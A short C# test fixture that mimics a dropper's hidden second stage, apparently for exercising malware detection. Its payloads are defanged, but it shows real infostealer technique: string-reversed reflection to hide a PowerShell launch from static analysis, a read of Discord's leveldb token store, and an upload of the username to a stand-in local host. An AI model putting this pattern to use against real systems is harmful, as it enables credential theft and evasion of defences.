// Test fixture: the "second stage" a dropper hides as base64 inside a script.
// Even if it really ran, it would only do harmless things (127.0.0.1, a folder that doesn't exist, printing a string).
using System;
using System.IO;
using System.Net;

namespace P
{
    public static class Stage2
    {
        static string D(string s) { var c = s.ToCharArray(); Array.Reverse(c); return new string(c); }

        public static void Go()
        {
            // Process.Start via reflection so static analysis has a harder time seeing it.
            var t = Type.GetType(D("metsyS ,ssecorP.scitsongaiD.metsyS"));
            var m = t.GetMethod(D("tratS"), new[] { typeof(string), typeof(string) });
            m.Invoke(null, new object[] { D("exe.llehsrewop"), "-NoProfile -Command Write-Output haetae-test" });

            var app = Environment.GetEnvironmentVariable("APPDATA");
            var leveldb = Path.Combine(app, "discord", "Local Storage", "leveldb");
            foreach (var f in Directory.GetFiles(leveldb)) File.ReadAllText(f);
            new WebClient().UploadString("http://127.0.0.1:9/haetae-test", Environment.UserName);
        }
    }
}
